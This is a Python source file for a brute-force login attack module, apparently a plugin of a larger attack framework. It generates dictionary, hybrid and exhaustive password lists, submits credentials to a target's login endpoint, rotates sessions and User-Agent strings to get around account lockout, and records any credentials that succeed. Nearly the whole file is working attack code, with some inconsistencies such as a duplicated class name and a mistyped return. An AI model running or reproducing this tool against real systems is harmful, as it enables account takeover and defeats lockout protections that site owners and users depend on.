#!/usr/bin/env python3
"""
Brute Force Password Attack Module
Advanced password testing with authentication protection bypass
"""

import asyncio
import aiohttp
import time
import random
import string
import hashlib
import itertools
from typing import Dict, List, Any, Optional, Set
from urllib.parse import urljoin
import requests
from requests.sessions import Session
from .base_attack import BaseAttack

try:
    from attacks.brute_force import BruteForceAttack
    from attacks.auth_protection_test import AuthProtectionTest
    from attacks.credential_stuffing import CredentialStuffingAttack
    PASSWORD_ATTACKS_AVAILABLE = True
except ImportError as e:
    print(f"Password attack modules not available: {e}")
    PASSWORD_ATTACKS_AVAILABLE = False

class BruteForceAttack(BaseAttack):
    """Advanced brute force password attack with multiple strategies"""
    
    def __init__(self):
        super().__init__()
        self.category = "Authentication"
        
        # Attack statistics
        self.attempts = 0
        self.successful_logins = []
        self.failed_attempts = 0
        self.lockout_bypassed = 0
        self.passwords_tested = set()
        
        # Session management
        self.sessions = []
        self.current_session_index = 0
        
        # Built-in password dictionaries
        self.common_passwords = [
            "password", "123456", "password123", "admin", "letmein",
            "welcome", "monkey", "1234567890", "password1", "qwerty",
            "abc123", "Password1", "password!", "123456789", "welcome123",
            "admin123", "root", "toor", "pass", "test", "guest", "user",
            "login", "changeme", "secret", "default", "master", "super",
            "administrator", "god", "love", "sex", "god", "money", "jesus"
        ]
        
        self.top_1000_passwords = self._load_common_passwords()
    
    def get_name(self) -> str:
        """Return the name of the attack"""
        return "Brute Force Password Attack"
    
    def get_description(self) -> str:
        """Return the description of the attack"""
        return "Comprehensive password testing with lockout bypass techniques"
    
    def get_parameters(self) -> Dict[str, Any]:
        """Define attack parameters"""
        return [
            {
                "name": "attack_mode",
                "type": "select",
                "description": "Type of brute force attack",
                "options": ["dictionary", "hybrid", "brute_force", "credential_stuffing", "rainbow_table"],
                "default": "dictionary"
            },
            {
                "name": "username_list",
                "type": "text",
                "description": "Comma-separated usernames to test",
                "default": "admin,administrator,root,user,test,guest,demo"
            },
            {
                "name": "password_list",
                "type": "text", 
                "description": "Custom password list (comma-separated) or 'builtin' for common passwords",
                "default": "builtin"
            },
            {
                "name": "max_attempts_per_user",
                "type": "int",
                "description": "Maximum attempts per username",
                "min": 1,
                "max": 1000,
                "default": 50
            },
            {
                "name": "delay_between_attempts",
                "type": "float",
                "description": "Delay between attempts (seconds)",
                "min": 0.1,
                "max": 10.0,
                "default": 1.0
            },
            {
                "name": "concurrent_sessions",
                "type": "int",
                "description": "Number of concurrent sessions to bypass lockout",
                "min": 1,
                "max": 20,
                "default": 5
            },
            {
                "name": "use_user_agent_rotation",
                "type": "bool",
                "description": "Rotate User-Agent headers",
                "default": True
            },
            {
                "name": "use_proxy_rotation",
                "type": "bool",
                "description": "Use proxy rotation (if available)",
                "default": False
            },
            {
                "name": "lockout_bypass_method",
                "type": "select",
                "description": "Method to bypass account lockout",
                "options": ["session_rotation", "ip_rotation", "delay_escalation", "captcha_solving"],
                "default": "session_rotation"
            },
            {
                "name": "login_endpoint",
                "type": "string",
                "description": "Login endpoint path (e.g., /login, /auth)",
                "default": "/login"
            },
            {
                "name": "username_field",
                "type": "string",
                "description": "Username field name",
                "default": "username"
            },
            {
                "name": "password_field",
                "type": "string",
                "description": "Password field name", 
                "default": "password"
            }
        ]
    
    def _load_common_passwords(self) -> List[str]:
        """Load top 1000 most common passwords"""
        # This would normally load from a file, but for demo we'll use a subset
        additional_passwords = [
            "123456", "password", "12345678", "qwerty", "123456789", "12345",
            "1234", "111111", "1234567", "dragon", "123123", "baseball",
            "abc123", "football", "monkey", "letmein", "696969", "shadow",
            "master", "666666", "qwertyuiop", "123321", "mustang", "1234567890",
            "michael", "654321", "pussy", "superman", "1qaz2wsx", "7777777",
            "fuckyou", "121212", "000000", "qazwsx", "123qwe", "killer",
            "trustno1", "jordan", "jennifer", "zxcvbnm", "asdfgh", "hunter",
            "buster", "soccer", "harley", "batman", "andrew", "tigger",
            "sunshine", "iloveyou", "fuckme", "2000", "charlie", "robert",
            "thomas", "hockey", "ranger", "daniel", "starwars", "klaster",
            "112233", "george", "asshole", "computer", "michelle", "jessica",
            "pepper", "1111", "zxcvbn", "555555", "11111111", "131313"
        ]
        return self.common_passwords + additional_passwords
    
    def _get_user_agents(self) -> List[str]:
        """Get list of user agents for rotation"""
        return [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:89.0) Gecko/20100101 Firefox/89.0",
            "Mozilla/5.0 (X11; Linux x86_64; rv:89.0) Gecko/20100101 Firefox/89.0",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/91.0.864.59",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15"
        ]
    
    def _create_sessions(self, concurrent_sessions: int) -> None:
        """Create multiple sessions for lockout bypass"""
        self.sessions = []
        user_agents = self._get_user_agents()
        
        for i in range(concurrent_sessions):
            session = requests.Session()
            session.headers.update({
                'User-Agent': random.choice(user_agents),
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1',
            })
            self.sessions.append(session)
    
    def _get_next_session(self) -> Session:
        """Get next session for rotation"""
        session = self.sessions[self.current_session_index]
        self.current_session_index = (self.current_session_index + 1) % len(self.sessions)
        return session
    
    def _generate_passwords(self, attack_mode: str, custom_passwords: Optional[List[str]] = None) -> List[str]:
        """Generate passwords based on attack mode"""
        passwords = []
        
        if attack_mode == "dictionary":
            if custom_passwords and custom_passwords != ["builtin"]:
                passwords = custom_passwords
            else:
                passwords = self.top_1000_passwords
                
        elif attack_mode == "hybrid":
            # Dictionary + common patterns
            base_passwords = self.common_passwords[:20]
            for password in base_passwords:
                passwords.extend([
                    password,
                    password + "123",
                    password + "1",
                    password + "!",
                    password + "2023",
                    password + "2024",
                    password.capitalize(),
                    password.upper(),
                    "123" + password,
                    "!" + password
                ])
                
        elif attack_mode == "brute_force":
            # Generate brute force combinations (limited for demo)
            chars = string.ascii_lowercase + string.digits
            for length in range(4, 7):  # 4-6 character passwords
                for combo in itertools.islice(itertools.product(chars, repeat=length), 1000):
                    passwords.append(''.join(combo))
                    
        elif attack_mode == "credential_stuffing":
            # Common username:password combinations
            passwords = [
                "admin", "password", "123456", "admin123", "root", "toor",
                "guest", "user", "test", "demo", "administrator", "changeme"
            ]
            
        elif attack_mode == "rainbow_table":
            # Simulate rainbow table attack with common hash patterns
            passwords = self._generate_rainbow_passwords()
            
        return passwords
    
    def _generate_rainbow_passwords(self) -> List[str]:
        """Generate passwords that would be in rainbow tables"""
        rainbow_passwords = []
        
        # Common patterns found in rainbow tables
        patterns = [
            "password", "123456", "qwerty", "abc123", "admin", "letmein",
            "welcome", "monkey", "dragon", "master", "shadow", "12345",
            "football", "baseball", "superman", "batman", "princess"
        ]
        
        # Add variations
        for pattern in patterns:
            rainbow_passwords.extend([
                pattern,
                pattern + "1",
                pattern + "123",
                pattern + "!",
                pattern.capitalize(),
                pattern.upper(),
                pattern[::-1]  # Reverse
            ])
            
        return rainbow_passwords
    
    async def _attempt_login(self, session: Session, username: str, password: str, 
                           target: Dict[str, Any], params: Dict[str, Any]) -> Dict[str, Any]:
        """Attempt single login"""
        try:
            login_url = f"http://{target['host']}:{target['port']}{params['login_endpoint']}"
            
            # Prepare login data
            login_data = {
                params['username_field']: username,
                params['password_field']: password
            }
            
            # Add CSRF token if needed (would need to fetch it first)
            # This is a simplified version
            
            start_time = time.time()
            response = session.post(login_url, data=login_data, timeout=10)
            duration = time.time() - start_time
            
            # Analyze response to determine success/failure
            result = {
                'username': username,
                'password': password,
                'status_code': response.status_code,
                'response_time': duration,
                'response_length': len(response.content),
                'success': False,
                'lockout_detected': False,
                'captcha_detected': False
            }
            
            # Success indicators
            success_indicators = [
                'dashboard', 'welcome', 'logout', 'profile', 'settings',
                'success', 'logged in', 'authentication successful'
            ]
            
            # Failure indicators
            failure_indicators = [
                'invalid', 'incorrect', 'failed', 'error', 'denied',
                'unauthorized', 'forbidden', 'authentication failed'
            ]
            
            # Lockout indicators
            lockout_indicators = [
                'locked', 'blocked', 'suspended', 'disabled', 'too many attempts',
                'account locked', 'temporarily disabled', 'rate limited'
            ]
            
            # CAPTCHA indicators
            captcha_indicators = [
                'captcha', 'recaptcha', 'verification', 'prove you are human',
                'security check', 'image verification'
            ]
            
            response_text = response.text.lower()
            
            # Check for success
            if (response.status_code == 200 and 
                any(indicator in response_text for indicator in success_indicators) and
                not any(indicator in response_text for indicator in failure_indicators)):
                result['success'] = True
                
            # Check for lockout
            if any(indicator in response_text for indicator in lockout_indicators):
                result['lockout_detected'] = True
                
            # Check for CAPTCHA
            if any(indicator in response_text for indicator in captcha_indicators):
                result['captcha_detected'] = True
                
            return result
            
        except Exception as e:
            return {
                'username': username,
                'password': password,
                'error': str(e),
                'success': False,
                'lockout_detected': False,
                'captcha_detected': False
            }
    
    def _execute_attack(self) -> None:
        """Execute the actual attack logic"""
        import asyncio
        asyncio.run(self.execute(self.target, self.params))
    
    async def execute(self, target: Dict[str, Any], params: Dict[str, Any]) -> None:
        """Execute brute force attack"""
        try:
            self.running = True
            self.start_time = time.time()
            
            # Parse parameters
            attack_mode = params.get('attack_mode', 'dictionary')
            username_list = [u.strip() for u in params.get('username_list', 'admin').split(',')]
            password_input = params.get('password_list', 'builtin')
            max_attempts = params.get('max_attempts_per_user', 50)
            delay = params.get('delay_between_attempts', 1.0)
            concurrent_sessions = params.get('concurrent_sessions', 5)
            
            # Prepare password list
            if password_input == 'builtin':
                custom_passwords = None
            else:
                custom_passwords = [p.strip() for p in password_input.split(',')]
            
            passwords = self._generate_passwords(attack_mode, custom_passwords)[:max_attempts]
            
            # Create sessions for lockout bypass
            self._create_sessions(concurrent_sessions)
            
            self.log(f"Starting {attack_mode} attack with {len(passwords)} passwords against {len(username_list)} users")
            
            total_combinations = len(username_list) * len(passwords)
            current_combination = 0
            
            # Attack each username
            for username in username_list:
                if not self.running:
                    break
                    
                self.log(f"Testing username: {username}")
                consecutive_failures = 0
                lockout_detected = False
                
                for password in passwords:
                    if not self.running:
                        break
                        
                    current_combination += 1
                    progress = (current_combination / total_combinations) * 100
                    
                    # Get session (rotation for lockout bypass)
                    session = self._get_next_session()
                    
                    # Attempt login
                    result = await self._attempt_login(session, username, password, target, params)
                    
                    self.attempts += 1
                    self.passwords_tested.add(password)
                    
                    # Update statistics
                    stats = {
                        'attempts': self.attempts,
                        'current_username': username,
                        'current_password': password,
                        'passwords_tested': len(self.passwords_tested),
                        'successful_logins': len(self.successful_logins),
                        'progress_percent': progress,
                        'lockout_bypassed': self.lockout_bypassed
                    }
                    
                    await self.update_progress(stats)
                    
                    # Handle results
                    if result['success']:
                        self.successful_logins.append({
                            'username': username,
                            'password': password,
                            'timestamp': time.time()
                        })
                        self.log(f"SUCCESS! Found credentials: {username}:{password}")
                        
                        # Continue or stop based on configuration
                        if params.get('stop_on_success', False):
                            break
                            
                    elif result['lockout_detected']:
                        lockout_detected = True
                        self.log(f"Lockout detected for {username}, implementing bypass strategy")
                        
                        # Implement lockout bypass
                        bypass_method = params.get('lockout_bypass_method', 'session_rotation')
                        if bypass_method == 'session_rotation':
                            # Already using session rotation
                            pass
                        elif bypass_method == 'delay_escalation':
                            delay *= 2  # Double delay after lockout
                            self.log(f"Increased delay to {delay} seconds")
                        elif bypass_method == 'ip_rotation':
                            # Would implement IP rotation here
                            self.log("IP rotation not implemented in demo")
                            
                        self.lockout_bypassed += 1
                        
                    elif result['captcha_detected']:
                        self.log(f"CAPTCHA detected for {username}, implementing bypass")
                        # Would implement CAPTCHA solving here
                        
                    else:
                        consecutive_failures += 1
                        self.failed_attempts += 1
                    
                    # Adaptive delay
                    if lockout_detected:
                        await asyncio.sleep(delay * 2)  # Longer delay if lockout detected
                    else:
                        await asyncio.sleep(delay)
                    
                    # Break if too many consecutive failures (possible lockout)
                    if consecutive_failures >= 3 and not lockout_detected:
                        self.log(f"Too many failures for {username}, moving to next user")
                        break
            
            # Final statistics
            duration = time.time() - self.start_time
            final_stats = {
                'duration': duration,
                'total_attempts': self.attempts,
                'successful_logins': len(self.successful_logins),
                'failed_attempts': self.failed_attempts,
                'passwords_tested': len(self.passwords_tested),
                'lockout_bypassed': self.lockout_bypassed,
                'success_rate': (len(self.successful_logins) / self.attempts * 100) if self.attempts > 0 else 0,
                'attempts_per_second': self.attempts / duration if duration > 0 else 0
            }
            
            await self.update_progress(final_stats)
            self.log(f"Attack completed: {len(self.successful_logins)} successful logins found")
            
        except Exception as e:
            self.log(f"Attack failed: {str(e)}")
            raise
        finally:
            self.running = False
            # Clean up sessions
            for session in self.sessions:
                session.close()
    
    def stop(self) -> None:
        """Stop the attack"""
        self.running = False
        self.log("Brute force attack stopped")
    
    def get_results(self) -> Dict[str, Any]:
        """Get attack results"""
        return {
            'successful_logins': self.successful_logins,
            'total_attempts': self.attempts,
            'failed_attempts': self.failed_attempts,
            'passwords_tested': len(self.passwords_tested),
            'lockout_bypassed': self.lockout_bypassed,
            'attack_duration': time.time() - self.start_time if self.start_time else 0
        }
